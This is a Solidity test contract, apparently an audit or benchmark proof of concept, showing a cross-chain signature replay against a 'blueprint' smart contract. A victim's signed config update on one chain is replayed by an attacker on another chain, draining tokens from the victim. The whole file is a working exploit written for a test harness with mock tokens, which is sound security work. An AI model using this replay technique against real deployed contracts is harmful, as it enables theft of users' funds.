// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_391_L02_r1 is ExhibitHarness {
    uint256 constant VICTIM_PK = 0xB0B;
    uint256 constant ATTACKER_PK = 0xA11CE;
    uint256 constant UPDATE_COST = 100e18;

    address victim;
    address attacker;

    string constant BASE64_PROPOSAL = "proposal";
    string constant SERVER_URL = "https://server";
    string constant UPDATED_CONFIG = "updated-config";
    string constant SIGNING_DOMAIN = "app.crestal.network";

    function _setup() private {
        victim = vm.addr(VICTIM_PK);
        attacker = vm.addr(ATTACKER_PK);

        _victim(victim);
        _attacker(attacker);
        _protocol(blueprint.feeCollectionWalletAddress());

        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 0);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), UPDATE_COST);

        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function _createDeployment() private returns (bytes32 requestID) {
        vm.prank(victim);
        requestID = blueprint.createAgentWithToken(
            projectId,
            BASE64_PROPOSAL,
            workerAddress,
            SERVER_URL,
            address(mockToken)
        );
    }

    function _signUpdate() private view returns (bytes memory sig) {
        bytes32 digest = blueprint.getRequestDeploymentDigest(
            projectId,
            UPDATED_CONFIG,
            SIGNING_DOMAIN
        );
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(VICTIM_PK, digest);
        sig = abi.encodePacked(r, s, v);
    }

    function exploit() internal override {
        _setup();

        // Simulate Base chain.
        vm.chainId(8453);

        bytes32 requestID = _createDeployment();
        bytes memory sig = _signUpdate();

        // Victim legitimately submits the signed update on Base.
        vm.prank(victim);
        blueprint.updateWorkerDeploymentConfigWithSig(
            address(mockToken),
            projectId,
            requestID,
            UPDATED_CONFIG,
            sig
        );

        uint256 balanceAfterBase = mockToken.balanceOf(victim);

        // Simulate another EVM chain with the same BlueprintCore address.
        vm.chainId(1);

        // Attacker replays the same signature on the other chain.
        vm.prank(attacker);
        blueprint.updateWorkerDeploymentConfigWithSig(
            address(mockToken),
            projectId,
            requestID,
            UPDATED_CONFIG,
            sig
        );

        uint256 balanceAfterReplay = mockToken.balanceOf(victim);
        assertEq(
            balanceAfterBase - balanceAfterReplay,
            UPDATE_COST,
            "cross-chain replay did not drain victim"
        );
    }
}
